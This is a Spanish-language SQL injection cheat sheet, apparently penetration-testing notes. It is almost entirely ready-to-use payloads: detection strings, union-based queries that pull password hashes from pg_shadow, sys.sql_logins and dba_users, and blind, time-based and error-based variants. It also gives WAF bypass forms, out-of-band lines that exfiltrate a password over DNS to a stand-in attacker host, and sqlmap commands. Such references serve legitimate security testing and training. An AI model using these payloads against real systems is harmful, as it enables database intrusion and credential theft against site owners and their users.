# 💉 SQLi — SQL Injection

**Tags:** sqli, injection, database, web

---

## Detección

```sql
'
''
`
')
"))
' OR '1'='1
' OR 1=1--
" OR 1=1--
' OR 'x'='x
```

## Union-Based — Detección de columnas

```sql
ORDER BY 1--
ORDER BY 2--
ORDER BY N-- (hasta error)
UNION SELECT NULL--
UNION SELECT NULL,NULL--
UNION SELECT NULL,NULL,NULL--
```

## Union-Based — Extracción de datos

```sql
-- MySQL
UNION SELECT table_name,NULL FROM information_schema.tables--
UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--
UNION SELECT username,password FROM users--

-- PostgreSQL
UNION SELECT table_name,NULL FROM information_schema.tables--
UNION SELECT usename,passwd FROM pg_shadow--

-- MSSQL
UNION SELECT table_name,NULL FROM information_schema.tables--
UNION SELECT name,password_hash FROM sys.sql_logins--

-- Oracle
UNION SELECT table_name,NULL FROM all_tables--
UNION SELECT username,password FROM dba_users--
```

## Blind Boolean-Based

```sql
' AND 1=1--   (verdadero)
' AND 1=2--   (falso)
' AND SUBSTRING(username,1,1)='a'--
' AND (SELECT COUNT(*) FROM users)>0--
```

## Blind Time-Based

```sql
-- MySQL
' AND SLEEP(5)--
' OR SLEEP(5)--

-- MSSQL
'; WAITFOR DELAY '0:0:5'--
' AND 1=1; WAITFOR DELAY '0:0:5'--

-- PostgreSQL
'; SELECT pg_sleep(5)--
' AND 1=(SELECT 1 FROM pg_sleep(5))--

-- Oracle
' AND 1=dbms_pipe.receive_message(('a'),5)--
```

## Error-Based

```sql
-- MySQL
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--
' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT((SELECT database()),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--

-- MSSQL
' AND 1=CONVERT(int,(SELECT TOP 1 table_name FROM information_schema.tables))--
```

## Out-of-Band (OOB)

```sql
-- MySQL — DNS exfiltración (requiere FILE privilege)
LOAD_FILE(CONCAT('\\\\',(SELECT password FROM users LIMIT 1),'.attacker.com\\x'))

-- MSSQL
EXEC master..xp_dirtree '\\ATTACKER\x'
```

## Bypass WAF

```sql
' /*!UNION*/ /*!SELECT*/ NULL--
'/**/UNION/**/SELECT/**/NULL--
' UNION%0ASELECT NULL--
' uNiOn SeLeCt NULL--
```

## Herramientas

- `sqlmap -u "URL?id=1" --dbs` — Automatización completa
- `sqlmap -u "URL" --data "user=a&pass=b" -p user`
- `sqlmap --cookie="session=X" -u URL --level=5 --risk=3`

## Referencias

- https://portswigger.net/web-security/sql-injection/cheat-sheet
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/SQL%20Injection
